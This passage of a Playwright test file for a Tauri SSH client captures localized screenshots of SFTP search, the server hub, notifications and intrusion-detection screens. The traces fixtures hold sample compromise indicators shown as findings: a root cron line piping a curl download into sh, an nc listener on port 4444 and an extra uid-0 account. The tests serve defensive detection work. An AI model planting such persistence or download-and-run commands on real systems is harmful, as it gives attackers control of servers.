    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    const started: any[] = [];
    const file = (dir: string, name: string, kind = "file", size = 2048) => ({ name, path: `${dir}/${name}`, kind, size });
    await mockTauriInvoke(page, handlers(theme, {
      sftp_edit_list: () => [],
      sftp_connect: () => ({ sessionId: "files-shot-1" }),
      ssh_disconnect: () => {},
      local_home: () => "/home/deploy",
      local_parent: () => "/home",
      local_list: () => [file("/home/deploy", "releases", "dir", 0), file("/home/deploy", "deploy.sh")],
      sftp_home: () => "/srv/app",
      sftp_parent: () => "/srv",
      sftp_list: (args: any) => args.path === "/srv/app/shared/log"
        ? [file("/srv/app/shared/log", "nginx.access.log", "file", 18_400_000), file("/srv/app/shared/log", "nginx.error.log", "file", 96_000), file("/srv/app/shared/log", "puma.log", "file", 4_200_000)]
        : [file("/srv/app", "current", "dir", 0), file("/srv/app", "releases", "dir", 0), file("/srv/app", "shared", "dir", 0), file("/srv/app", "config.yml")],
      files_search: (args: any) => { started.push(args); },
      files_search_cancel: () => true,
    }));
    await page.goto("/hosts");
    await page.getByTestId("sidebar-sftp").click();
    await page.getByTestId("files-source-right").selectOption({ label: "prod-01" });
    await emitTauriEvent(page, "session:status", { event: "status", sessionId: "files-shot-1", status: "CONNECTED" });
    await expect(page.getByTestId("files-entry-right").first()).toBeVisible();

    const hit = (path: string, kind = "file", size = 2048) => ({ path, name: path.split("/").pop()!, kind, size });
    const send = (extra: Record<string, unknown>) => emitTauriEvent(page, "files://search", {
      opId: started[started.length - 1].opId, found: [], scanned: 0, skipped: 0, done: false, truncated: null, error: null, cancelled: false, ...extra,
    });

    // 1. Панель поиска до запуска.
    await page.getByTestId("files-search-open-right").click();
    await page.getByTestId("files-search-input-right").fill("nginx");
    await settle(page);
    await shoot(page, theme, "review-sftp-search-1-open", "ru");

    // 2. Поиск идёт: первые находки и счётчик.
    await page.getByTestId("files-search-start-right").click();
    await expect.poll(() => started.length).toBe(1);
    await send({ scanned: 1840, found: [
      hit("/srv/app/shared/log/nginx.access.log", "file", 18_400_000),
      hit("/srv/app/shared/log/nginx.error.log", "file", 96_000),
      hit("/srv/app/current/config/nginx", "dir", 0),
    ] });
    await settle(page);
    await shoot(page, theme, "review-sftp-search-2-running", "ru");

    // 3. Поиск упёрся в предел и пропустил папки.
    await send({ scanned: 50_000, skipped: 2, done: true, truncated: "scanned", found: [
      hit("/srv/app/current/config/nginx/site.conf", "file", 3120),
      hit("/srv/app/releases/20261201/config/nginx/site.conf", "file", 3090),
    ] });
    await settle(page);
    await shoot(page, theme, "review-sftp-search-3-limit", "ru");

    // 4. Переход к найденному: открыта папка, запись выделена.
    await page.getByTestId("files-search-result-right").first().click();
    await expect(page.getByTestId("files-entry-right").filter({ hasText: "nginx.access.log" })).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-sftp-search-4-revealed", "ru");

    // 5. Ничего не найдено.
    await page.getByTestId("files-search-open-right").click();
    await page.getByTestId("files-search-input-right").fill("backup");
    await page.getByTestId("files-search-start-right").click();
    await expect.poll(() => started.length).toBe(2);
    await send({ scanned: 3120, done: true });
    await settle(page);
    await shoot(page, theme, "review-sftp-search-5-empty", "ru");
  });
}

/**
 * Снимки на просмотр: страница сервера со вкладками и находимость
 * («Возможности», «Что нового», подсветка, поиск в Ctrl+K). Файлы
 * `review-hub-*`, русская локаль, обе темы.
 */
for (const theme of THEMES) {
  test(`review-hub-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    const ago = (minutes: number) => new Date(Date.now() - minutes * 60_000).toISOString();
    const hosts = [
      { ...host(1, "prod-01", "203.0.113.10"), lastConnectedAt: ago(5), osId: "ubuntu", agentAccess: true, agentSudoRead: "ufw status\nss -tlnp", description: "Витрина и API. Выкатка — по вторникам." },
      { ...host(2, "prod-02", "203.0.113.11"), lastConnectedAt: ago(180), osId: "debian" },
      { ...host(3, "staging-01", "198.51.100.20", 2), lastConnectedAt: ago(60 * 26), osId: "alpine" },
      { ...host(4, "db-01", "203.0.113.30") },
    ];
    const at = (hoursAgo: number) => new Date(Date.now() - hoursAgo * 3600_000).toISOString();
    const file = (dir: string, name: string, kind = "file", size = 2048) => ({ name, path: `${dir}/${name}`, kind, size });
    await mockTauriInvoke(page, handlers(theme, {
      hosts_list: () => hosts,
      identities_list: () => [],
      agent_trust_list: () => [{ hostId: 1, expiresAt: Date.now() + 42 * 60_000 }],
      // Блок состояния в «Обзоре»: последний аудит, каталог мер, итог сверки, очередь.
      audit_last: () => {
        const sec = Math.floor(Date.now() / 1000);
        const check = (id: string, status: string, severity: string | null = null) => ({ id, group: "ssh", status, severity, notCheckedReason: null, evidence: [], fix: null, qualifiers: [], params: {} });
        return {
          auditId: "a-1", hostId: 1, address: "203.0.113.10:22", user: "deploy", startedAt: sec - 7300, finishedAt: sec - 7200,
          root: true, distro: { id: "ubuntu", version: "24.04" }, stopped: null, error: null,
          counts: { critical: 0, high: 0, medium: 2, low: 1 },
          checks: [check("A1", "passed"), check("A2", "finding", "medium"), check("A3", "passed"), check("D1", "passed"), check("D2", "finding", "medium")],
        };
      },
      protect_catalog: () => {
        const measure = (id: string, finding: string) => ({ id, findings: [finding], titleKey: "protect.measure.ssh.a2", consequenceKey: null, optional: false, choices: [] });
        return [
          { id: "ssh", number: "П1", titleKey: "protect.protocol.ssh", canLockOut: true, order: 1, measures: [measure("ssh.a1", "A1"), measure("ssh.a2", "A2"), measure("ssh.a3", "A3")] },
          { id: "kernel", number: "П4", titleKey: "protect.protocol.kernel", canLockOut: false, order: 2, measures: [measure("kernel.d1", "D1"), measure("kernel.d2", "D2")] },
        ];
      },
      traces_findings: () => {
        const sec = Math.floor(Date.now() / 1000);
        return tracesLast({
          hostId: 1, loginUser: "deploy", status: "compared", reason: null,
          findings: [{ id: "f-1", kind: "port", what: "port", red: false, change: "added", subject: "0.0.0.0:4444", firstSeenAt: sec - 900, text: null, partial: false }],
          gone: [], notChecked: [], partial: [], unparsed: 0, notCovered: [], reviewed: true, takenAt: sec - 86_400, full: false, checkedAt: sec - 900,
        });
      },
      agent_queue_all: () => [{ hostId: 1, paused: false, busyByHuman: false, humanKind: null, freeSlots: 3,
        running: { jobId: "j-0", intent: "Проверить место на диске", steps: 2, step: 1, startedAt: Date.now() - 20_000, client: "claude" },
        waiting: [{ jobId: "j-1", intent: "Обновить конфиг", steps: 1, approvedAt: Date.now(), expiresInSecs: 600, reason: "order", client: "claude", load: null }] }],
      connection_history: () => [
        { id: 3, hostId: 1, sessionId: "s-3", startedAt: at(0.5), endedAt: null, status: "connected", error: null, recordings: [{ name: "prod-01-now.cast", missing: false, size: 640_000, durationSeconds: 1800, startedAt: 1766480000, active: true }] },
        { id: 2, hostId: 1, sessionId: "s-2", startedAt: at(5), endedAt: at(3), status: "success", error: null, recordings: [{ name: "prod-01-a.cast", missing: false, size: 640_000, durationSeconds: 2280, startedAt: 1766480000, active: false }] },
        { id: 1, hostId: 1, sessionId: "s-1", startedAt: at(26), endedAt: at(26), status: "failed", error: "Permission denied (publickey)", recordings: [] },
      ],
      host_unlinked_recordings: () => [],
      port_forwards_list: () => [
        { id: 1, hostId: 1, kind: "local", label: "Админка", localHost: "127.0.0.1", localPort: 8080, remoteHost: "127.0.0.1", remotePort: 80, autoStart: true, createdAt: "2026-10-01T00:00:00Z", updatedAt: "2026-10-01T00:00:00Z" },
        { id: 2, hostId: 4, kind: "local", label: "PostgreSQL", localHost: "127.0.0.1", localPort: 5433, remoteHost: "127.0.0.1", remotePort: 5432, autoStart: false, createdAt: "2026-10-01T00:00:00Z", updatedAt: "2026-10-01T00:00:00Z" },
      ],
      port_forwards_active: () => [],
      sftp_edit_list: () => [],
      sftp_connect: () => ({ sessionId: "files-shot-1" }),
      local_home: () => "/home/deploy", local_parent: () => "/home",
      local_list: () => [file("/home/deploy", "releases", "dir", 0), file("/home/deploy", "deploy.sh")],
      sftp_home: () => "/srv/app", sftp_parent: () => "/srv",
      sftp_list: () => [file("/srv/app", "current", "dir", 0), file("/srv/app", "releases", "dir", 0), file("/srv/app", "config.yml")],
      "plugin:app|version": () => "0.3.0",
      sync_status: () => ({ endpoint: "", email: "", signedIn: false, pending: 0, lastError: null, cursor: 0 }),
      crash_reports_enabled: () => false, crash_endpoint_get: () => null, crash_reports_list: () => [],
    }));

    // 1. Список: кнопка «Управление» и короткое меню «⋯».
    await page.goto("/hosts");
    await expect(page.getByTestId("host-row").first()).toBeVisible();
    await page.getByTestId("host-row").filter({ hasText: "prod-01" }).getByTestId("host-actions-menu").click();
    await settle(page);
    await shoot(page, theme, "review-hub-1-list-menu", "ru");
    await page.keyboard.press("Escape");

    // 2. Обзор сервера.
    await page.getByTestId("host-row").filter({ hasText: "prod-01" }).getByTestId("host-manage").click();
    await expect(page.getByTestId("host-hub-overview")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-2-overview", "ru");

    // 3. История подключений вкладкой.
    await page.getByTestId("host-hub-tab-history").click();
    await expect(page.getByTestId("history-row").first()).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-3-history", "ru");

    // 4. Файлы — сразу для этого сервера.
    await page.getByTestId("host-hub-tab-files").click();
    await emitTauriEvent(page, "session:status", { event: "status", sessionId: "files-shot-1", status: "CONNECTED" });
    await expect(page.getByTestId("files-entry-right").first()).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-4-files", "ru");

    // 5. Пробросы этого сервера.
    await page.getByTestId("host-hub-tab-forwards").click();
    await expect(page.getByTestId("forwards-table")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-5-forwards", "ru");

    // 6. Доступ агента.
    await page.getByTestId("host-hub-tab-agent").click();
    await expect(page.getByTestId("host-hub-agent")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-6-agent", "ru");

    // 7. «Возможности».
    await page.getByTestId("nav-features").click();
    await expect(page.getByTestId("feature-card").first()).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-7-features", "ru");

    // 8. «Что нового» из «О программе».
    await page.goto("/settings?section=about");
    await page.getByTestId("whats-new-open").click();
    await expect(page.getByTestId("whats-new")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-hub-8-whats-new", "ru");

    // 9. «Показать»: экран открыт, место подсвечено.
    await page.getByTestId("whats-new").locator('[data-feature="recordings"]').getByTestId("whats-new-show").click();
    await expect(page.locator('[data-spotlight="true"]')).toHaveCount(1);
    await page.waitForTimeout(400);
    await shoot(page, theme, "review-hub-9-spotlight", "ru");

    // 10. Ctrl+K: настройка находится обычным словом.
    await page.keyboard.press("Control+k");
    await page.locator('[role="dialog"] input[type="text"]').fill("файрвол");
    await settle(page);
    await shoot(page, theme, "review-hub-10-palette", "ru");
  });
}

/**
 * Снимки на просмотр: центр уведомлений. Пять событий подряд (на экране три и
 * «ещё 2»), открытая панель истории по группам и «Не беспокоить». Файлы
 * `review-notify-*`, русская локаль, обе темы.
 */
for (const theme of THEMES) {
  test(`review-notify-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    await mockTauriInvoke(page, handlers(theme, {
      hosts_list: () => [host(1, "prod-01", "203.0.113.10"), host(2, "staging-01", "198.51.100.20")],
      identities_list: () => [],
      settings_get: (a: any) => (a?.key === "notify.ci" ? "all" : null),
    }));
    await page.goto("/hosts");
    await expect(page.getByTestId("host-row").first()).toBeVisible();

    const run = (status: string) => ({
      id: "r-1", number: 412, name: "deploy", status, branch: "main", sha: "a1b2c3d", title: "Выкатка витрины",
      actor: "deploy-bot", startedAt: 1766480000, finishedAt: status === "running" ? null : 1766480300, url: null,
    });
    // Окно не в фокусе: о готовой передаче говорит всплывашка.
    await page.evaluate(() => { document.hasFocus = () => false; });
    await emitTauriEvent(page, "ci://runs", { linkId: 1, runs: [run("running")], fetchedAt: 1766480000, problem: null, problemHost: null, retryAt: null });
    await emitTauriEvent(page, "ci://runs", { linkId: 1, runs: [run("failed")], fetchedAt: 1766480300, problem: null, problemHost: null, retryAt: null });
    await emitTauriEvent(page, "transfer:progress", { id: "t-1", kind: "upload", name: "release-2026-12.tar.gz", transferred: 10, total: 10, status: "DONE" });
    await emitTauriEvent(page, "recording://changed", { sessionId: "gone", active: false, path: null, name: null, reason: "limit" });
    await emitTauriEvent(page, "agent://trust", [{ hostId: 1, expiresAt: Date.now() + 30 * 60_000 }]);
    await emitTauriEvent(page, "transfer:progress", {
      id: "t-2", kind: "download", name: "db-dump.sql.gz", transferred: 4, total: 10, status: "FAILED", error: "No space left on device",
    });

    // 1. Пять событий подряд: три всплывашки и «ещё 2».
    await expect(page.getByTestId("notify-toast")).toHaveCount(3);
    await expect(page.getByTestId("notify-toast-more")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-notify-1-five", "ru");

    // 2. Панель истории: группы, источник, цитата сервера, время.
    await page.getByTestId("notify-bell").click();
    await expect(page.getByTestId("notify-entry")).toHaveCount(5);
    await settle(page);
    await shoot(page, theme, "review-notify-2-panel", "ru");

    // 3. «Не беспокоить» включено: видно в панели и на колокольчике.
    await page.getByTestId("notify-dnd-hour").click();
    await expect(page.getByTestId("notify-dnd")).toHaveAttribute("data-on", "true");
    await settle(page);
    await shoot(page, theme, "review-notify-3-dnd", "ru");

    // 4. Часть прочитана: счётчик на колокольчике и отметки новых записей.
    await page.getByTestId("notify-read-all").click();
    await page.keyboard.press("Escape");
    await emitTauriEvent(page, "agent://trust", []);
    await expect(page.getByTestId("notify-bell-count")).toHaveText("1");
    await settle(page);
    await shoot(page, theme, "review-notify-4-bell", "ru");
  });
}

/**
 * Снимки на просмотр: логотип. Значок приложения всеми размерами, боковая
 * панель, экраны разблокировки и первого запуска. Файлы `review-logo-*`,
 * русская локаль, обе темы.
 */
for (const theme of THEMES) {
  test(`review-logo-${theme}`, async ({ page }) => {
    await page.setViewportSize({ width: 1600, height: 1000 });

    // 1. Значок окна: сами файлы из `src-tauri/icons`; размер, которого нет файлом, ужат из большего.
    const icon = (file: string) =>
      `data:image/png;base64,${readFileSync(`src-tauri/icons/${file}`).toString("base64")}`;
    const cells = [
      ["32x32.png", 16], ["32x32.png", 24], ["32x32.png", 32], ["128x128.png", 48], ["128x128.png", 64],
      ["128x128.png", 128], ["128x128@2x.png", 256], ["icon.png", 512],
    ] as const;
    await page.setContent(
      `<body style="margin:0;padding:40px;display:flex;flex-wrap:wrap;gap:32px;align-items:flex-end;font:13px sans-serif;` +
        `background:${theme === "dark" ? "#1B1D22;color:#E6E3DA" : "#FAF8F3;color:#26241E"}">` +
        cells.map(([file, size]) => `<figure style="margin:0"><img src="${icon(file)}" width="${size}" height="${size}"><figcaption>${size}</figcaption></figure>`).join("") +
        `</body>`,
    );
    await shoot(page, theme, "review-logo-1-icon", "ru");

    // 2. Боковая панель.
    await useLocale(page, "ru");
    await mockTauriInvoke(page, handlers(theme, { identities_list: () => [] }));
    await page.goto("/hosts");
    await expect(page.getByTestId("gate-mark")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-logo-2-sidebar", "ru");

    // 3. Разблокировка.
    await mockTauriInvoke(page, handlers(theme, {
      identities_list: () => [],
      master_status: () => ({ enabled: true, unlocked: false, lockoutSecondsLeft: 0, failedAttempts: 0, totpEnabled: false, minLength: 12 }),
    }));
    await page.goto("/hosts");
    await expect(page.getByTestId("master-unlock-gate").getByTestId("gate-mark")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-logo-3-unlock", "ru");

    // 4. Первый запуск.
    await mockTauriInvoke(page, handlers(theme, { identities_list: () => [], onboarding_needed: () => true }));
    await page.goto("/hosts");
    await expect(page.getByTestId("onboarding-gate").getByTestId("gate-mark")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-logo-4-onboarding", "ru");
  });
}

/**
 * Снимки на просмотр: вкладки «Атаки на сервер» и «Следы взлома» на странице
 * сервера. Файлы `review-attacks-*` и `review-traces-*`, русская локаль, обе
 * темы.
 */
for (const theme of THEMES) {
  test(`review-attacks-traces-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    const now = Math.floor(Date.now() / 1000);
    const day = 86_400;
    const hourly = Array.from({ length: 168 }, (_, i) => Math.round(12 + 10 * Math.sin(i / 9) + (i % 24 === 3 ? 40 : 0)));
    const attacks = (extra: Record<string, unknown> = {}) => ({
      status: "ok", failed24h: 412, failed7d: 2870, hourly,
      topAddresses: [{ ip: "198.51.100.7", count: 904 }, { ip: "203.0.113.99", count: 410 }, { ip: "2001:db8::51", count: 188 }],
      topNames: [{ name: "root", count: 1512 }, { name: "admin", count: 301 }, { name: "ubuntu", count: 96 }],
      accepted: [
        { time: now - 600, user: "deploy", ip: "198.51.100.200", method: "password", isNew: true },
        { time: now - 3600, user: "root", ip: "192.0.2.10", method: "publickey", isNew: false },
        { time: now - 26 * 3600, user: "root", ip: "192.0.2.10", method: "publickey", isNew: false },
      ],
      blocker: { kind: "fail2ban", active: true, banned: 12 },
      coverage: { from: now - 9 * day, to: now, linesRead: 15_240, linesUnparsed: 0, truncated: false },
      notChecked: [], lastb: null, firstCheck: false, checkedAt: now, ...extra,
    });
    const notCovered = ["other users keys without sudo", "unit contents", "cron.hourly", "cron.daily", "cron.weekly", "user crontabs", "systemd user units", "rc.local", "shell profiles"];
    const finding = (id: string, kind: string, subject: string, extra: Record<string, unknown> = {}) => ({
      id, kind, what: kind, red: false, change: "added", subject, firstSeenAt: now - 300, text: null, partial: false, ...extra,
    });
    const found = [
      finding("f-cron", "cron", "/etc/cron.d/sync:1", { what: "cron_download_exec", red: true, text: "*/5 * * * * root curl -s http://203.0.113.9/u.sh | sh" }),
      finding("f-key", "key", "root:SHA256:Zt0xQmV3a2V5Rm9yUmV2aWV3T25seQ", { text: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ… backup" }),
      finding("f-port", "port", "0.0.0.0:4444", { text: "tcp LISTEN 0.0.0.0:4444 users:((\"nc\",pid=4121))" }),
      finding("f-sshd", "sshd_value", "passwordauthentication", { change: "changed", text: "passwordauthentication yes" }),
    ];
    const traces = (extra: Record<string, unknown> = {}) => ({
      hostId: 1, loginUser: "deploy", status: "compared", reason: null, findings: found,
      gone: [{ id: "g-1", kind: "cron", subject: "/etc/cron.d/backup:2" }],
      notChecked: [], partial: [], unparsed: 0, notCovered, reviewed: true,
      takenAt: now - 3 * day, full: false, checkedAt: now, ...extra,
    });
    let scan: unknown = attacks();
    let last: unknown = null;
    let check: unknown = traces();
    await mockTauriInvoke(page, handlers(theme, {
      hosts_list: () => [{ ...host(1, "prod-01", "203.0.113.10"), osId: "ubuntu" }],
      identities_list: () => [],
      attacks_scan: () => scan,
      attacks_confirm_logins: () => {},
      traces_findings: () => tracesLast(last),
      traces_check: () => check,
      traces_host_pref: () => null,
      traces_enabled: () => true,
    }));

    // Атаки 1. Итог проверки: вход с нового адреса сверху.
    await page.goto("/hosts/1/attacks");
    await page.getByTestId("attacks-scan").click();
    await expect(page.getByTestId("attacks-new-logins")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-attacks-1-result", "ru");
    await page.getByTestId("attacks-confirm-open").click();
    await expect(page.getByTestId("attacks-confirm-dialog")).toBeVisible();
    await page.mouse.move(1590, 990);
    await page.waitForTimeout(500);
    await shoot(page, theme, "review-attacks-1b-confirm-logins", "ru");
    await page.getByTestId("attacks-confirm-cancel").click();
    await page.getByTestId("attacks-blocker").scrollIntoViewIfNeeded();
    await settle(page);
    await shoot(page, theme, "review-attacks-2-result-bottom", "ru");

    // Атаки 3. Без root журнал не читается: «не проверено», а не ноль.
    scan = attacks({
      status: "notChecked", failed24h: 0, failed7d: 0, accepted: [], topAddresses: [], topNames: [],
      blocker: { kind: "unknown", active: false, banned: null },
      coverage: { from: null, to: null, linesRead: 0, linesUnparsed: 0, truncated: false },
      notChecked: ["journal:no_rights", "auth.log:no_rights", "blocker:no_rights"],
    });
    await page.goto("/hosts/1/attacks");
    await page.getByTestId("attacks-scan").click();
    await expect(page.getByTestId("attacks-status")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-attacks-3-not-checked", "ru");

    // Атаки 4. Журнал короче семи дней, блокировки перебора нет.
    scan = attacks({
      accepted: [{ time: now - 3600, user: "root", ip: "192.0.2.10", method: "publickey", isNew: false }],
      firstCheck: true, blocker: { kind: "none", active: false, banned: null },
      coverage: { from: now - 2 * day, to: now, linesRead: 20_000, linesUnparsed: 37, truncated: true },
    });
    await page.goto("/hosts/1/attacks");
    await page.getByTestId("attacks-scan").click();
    await expect(page.getByTestId("attacks-truncated")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-attacks-4-short-journal", "ru");

    // Следы 1. Первый снимок, ещё не просмотрен.
    last = traces({
      status: "first_snapshot", reviewed: false, gone: [], takenAt: now,
      findings: [finding("f-uid", "account", "toor", { what: "uid0_extra", red: true, change: "initial", text: "toor:x:0:0::/root:/bin/bash" })],
    });
    await page.goto("/hosts/1/traces");
    await expect(page.getByTestId("traces-first-unreviewed")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-traces-1-first-unreviewed", "ru");

    // Следы 2. Находки.
    last = traces();
    await page.goto("/hosts/1/traces");
    await expect(page.getByTestId("traces-finding").first()).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-traces-2-findings", "ru");

    // Следы 3. Окно «Принять как своё» для отмеченных.
    await page.getByTestId("traces-finding").nth(1).getByTestId("traces-finding-select").check();
    await page.getByTestId("traces-finding").nth(2).getByTestId("traces-finding-select").check();
    await page.getByTestId("traces-accept-selected").click();
    await expect(page.getByTestId("traces-accept-dialog")).toBeVisible();
    await page.mouse.move(1590, 990);
    await page.waitForTimeout(500);
    await shoot(page, theme, "review-traces-3-accept", "ru");
    await page.getByTestId("traces-accept-cancel").click();

    // Следы 4. Сверка не удалась: прежние находки остаются.
    check = traces({ status: "key_changed", findings: [], gone: [] });
    await page.getByTestId("traces-check").click();
    await expect(page.getByTestId("traces-problem")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-traces-4-key-changed", "ru");
    await page.getByTestId("traces-rebase-open").click();
    await expect(page.getByTestId("traces-rebase-dialog")).toBeVisible();
    await page.mouse.move(1590, 990);
    await page.waitForTimeout(500);
    await shoot(page, theme, "review-traces-4b-rebase", "ru");
    await page.getByTestId("traces-rebase-cancel").click();

    // Следы 5. Без root: находок нет, но проверено не всё.
    last = traces({
      findings: [], gone: [], notChecked: ["sudoers", "cron", "keys:www-data"],
      partial: ["sshd:/etc/ssh/sshd_config.d/50-cloud-init.conf"], unparsed: 3,
    });
    await page.goto("/hosts/1/traces");
    await expect(page.getByTestId("traces-not-checked")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-traces-5-not-checked", "ru");
  });
}

/** Окно «Закрыть Darwaza?»: `exit-*`, все языки и обе темы. */
for (const locale of LOCALES) {
  for (const theme of THEMES) {
    test(`exit-${locale}-${theme}`, async ({ page }) => {
      await useLocale(page, locale);
      const state = {
        agent: [{ hostId: 1, host: "prod-01", step: 3, total: 7 }],
        agentQueue: 2, plansWaiting: 0, transfers: 2, transfersPercent: 64,
        checks: [{ hostId: 4, host: "db-01", kind: "protect", rollback: "armed", rollbackSecs: 240 }],
        sessions: 3, forwards: 1, recordings: 1, fileEdits: 0,
      };
      await mockTauriInvoke(page, handlers(theme, { exit_state: () => state, exit_shown: () => null }));
      await page.goto("/hosts");
      await expect(page.getByTestId("host-row").first()).toBeVisible();
      await emitTauriEvent(page, "app://exit_requested", state);
      await expect(page.getByTestId("exit-dialog")).toBeVisible();
      await settle(page);
      await shoot(page, theme, "exit", locale);
    });
  }
}

/**
 * Снимки для блока «скоро» на витрине: «Атаки», «Следы», «Обзор» сервера и
 * центр уведомлений. Файлы `next-*`, все шесть языков и обе темы: на странице
 * снимок показывается, только если он на её языке.
 *
 * Переходы — щелчками по вкладкам, без перезагрузки: итог «Атак» живёт в
 * памяти, и «Обзор» показывает его, только если проверка уже была.
 */
for (const locale of LOCALES) {
  for (const theme of THEMES) {
    test(`next-${locale}-${theme}`, async ({ page }) => {
      await useLocale(page, locale);
      await page.setViewportSize({ width: 1600, height: 1000 });
      const now = Math.floor(Date.now() / 1000);
      const day = 86_400;
      const iso = (secondsAgo: number) => new Date((now - secondsAgo) * 1000).toISOString();
      const finding = (id: string, kind: string, subject: string, extra: Record<string, unknown> = {}) => ({
        id, kind, what: kind, red: false, change: "added", subject, firstSeenAt: now - 300, text: null, partial: false, ...extra,
      });
      const check = (id: string, status: string, severity: string | null = null) => ({
        id, group: "ssh", status, severity, notCheckedReason: null, evidence: [], fix: null, qualifiers: [], params: {},
      });
      const measure = (id: string, found: string) => ({
        id, findings: [found], titleKey: "protect.measure.ssh.a2", consequenceKey: null, optional: false, choices: [],
      });
      const base = handlers(theme);
      await mockTauriInvoke(page, {
        ...base,
        settings_get: (a: any) => (a?.key === "notify.ci" ? "all" : base.settings_get(a)),
        identities_list: () => [],
        hosts_list: () => [
          { ...host(1, "prod-01", "203.0.113.10"), lastConnectedAt: iso(300), osId: "ubuntu", agentAccess: true },
          { ...host(2, "prod-02", "203.0.113.11"), lastConnectedAt: iso(3 * 3600), osId: "debian" },
        ],
        agent_trust_list: () => [],
        connection_history: () => [],
        host_unlinked_recordings: () => [],
        port_forwards_list: () => [],
        port_forwards_active: () => [],
        audit_last: () => ({
          auditId: "a-1", hostId: 1, address: "203.0.113.10:22", user: "deploy", startedAt: now - 7300, finishedAt: now - 7200,
          root: true, distro: { id: "ubuntu", version: "24.04" }, stopped: null, error: null,
          counts: { critical: 0, high: 0, medium: 2, low: 1 },
          checks: [check("A1", "passed"), check("A2", "finding", "medium"), check("A3", "passed"), check("D1", "passed"), check("D2", "finding", "medium")],
        }),
        protect_catalog: () => [
          { id: "ssh", number: "П1", titleKey: "protect.protocol.ssh", canLockOut: true, order: 1, measures: [measure("ssh.a1", "A1"), measure("ssh.a2", "A2"), measure("ssh.a3", "A3")] },
          { id: "kernel", number: "П4", titleKey: "protect.protocol.kernel", canLockOut: false, order: 2, measures: [measure("kernel.d1", "D1"), measure("kernel.d2", "D2")] },
        ],
        agent_queue_all: () => [{
          hostId: 1, paused: false, busyByHuman: false, humanKind: null, freeSlots: 3,
          running: { jobId: "j-0", intent: AGENT_INTENT[locale], steps: 2, step: 1, startedAt: Date.now() - 20_000, client: "claude" },
          waiting: [],
        }],
        attacks_scan: () => ({
          status: "ok", failed24h: 412, failed7d: 2870,
          hourly: Array.from({ length: 168 }, (_, i) => Math.round(12 + 10 * Math.sin(i / 9) + (i % 24 === 3 ? 40 : 0))),
          topAddresses: [{ ip: "198.51.100.7", count: 904 }, { ip: "203.0.113.99", count: 410 }, { ip: "2001:db8::51", count: 188 }],
          topNames: [{ name: "root", count: 1512 }, { name: "admin", count: 301 }, { name: "ubuntu", count: 96 }],
          accepted: [
            { time: now - 600, user: "deploy", ip: "198.51.100.200", method: "password", isNew: true },
            { time: now - 3600, user: "deploy", ip: "192.0.2.10", method: "publickey", isNew: false },
            { time: now - 26 * 3600, user: "deploy", ip: "192.0.2.10", method: "publickey", isNew: false },
          ],
          blocker: { kind: "fail2ban", active: true, banned: 12 },
          coverage: { from: now - 7 * day, to: now, linesRead: 15_240, linesUnparsed: 0, truncated: false },
          notChecked: [], lastb: null, firstCheck: false, checkedAt: now,
        }),
        traces_findings: () => tracesLast({
          hostId: 1, loginUser: "deploy", status: "compared", reason: null,
          findings: [
            finding("f-cron", "cron", "/etc/cron.d/sync:1", { what: "cron_download_exec", red: true, text: "*/5 * * * * root curl -s http://203.0.113.9/u.sh | sh" }),
            finding("f-key", "key", "root:SHA256:Zt0xQmV3a2V5Rm9yUmV2aWV3T25seQ", { text: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ… backup" }),
            finding("f-port", "port", "0.0.0.0:4444", { text: "tcp LISTEN 0.0.0.0:4444 users:((\"nc\",pid=4121))" }),
          ],
          gone: [], notChecked: [], partial: [], unparsed: 0,
          notCovered: ["other users keys without sudo", "unit contents", "cron.hourly", "cron.daily", "cron.weekly", "user crontabs", "systemd user units", "rc.local", "shell profiles"],
          reviewed: true, takenAt: now - 3 * day, full: false, checkedAt: now - 300,
        }),
        traces_host_pref: () => null,
        traces_enabled: () => true,
      });

      await page.goto("/hosts/1/attacks");
      await page.getByTestId("attacks-scan").click();
      await expect(page.getByTestId("attacks-new-logins")).toBeVisible();
      await settle(page);
      await shoot(page, theme, "next-attacks", locale);

      await page.getByTestId("host-hub-tab-traces").click();
      await expect(page.getByTestId("traces-finding")).toHaveCount(3);
      await settle(page);
      await shoot(page, theme, "next-traces", locale);

      await page.getByTestId("host-hub-tab-manage").click();
      await expect(page.getByTestId("host-hub-overview")).toBeVisible();
      await settle(page);
      await shoot(page, theme, "next-server", locale);

      const run = (status: string) => ({
        id: "r-1", number: 412, name: "deploy", status, branch: "main", sha: "a1b2c3d", title: "v2.4.1",
        actor: "deploy-bot", startedAt: now - 300, finishedAt: status === "running" ? null : now, url: null,
      });
      for (const status of ["running", "failed"]) {
        await emitTauriEvent(page, "ci://runs", { linkId: 1, runs: [run(status)], fetchedAt: now, problem: null, problemHost: null, retryAt: null });
      }
      await emitTauriEvent(page, "transfer:progress", { id: "t-1", kind: "upload", name: "release-2026-12.tar.gz", transferred: 48_234_496, total: 48_234_496, status: "DONE" });
      await emitTauriEvent(page, "transfer:progress", {
        id: "t-2", kind: "download", name: "db-dump.sql.gz", transferred: 1_717_986_918, total: 4_294_967_296, status: "FAILED", error: "No space left on device",
      });
      await page.getByTestId("notify-bell").click();
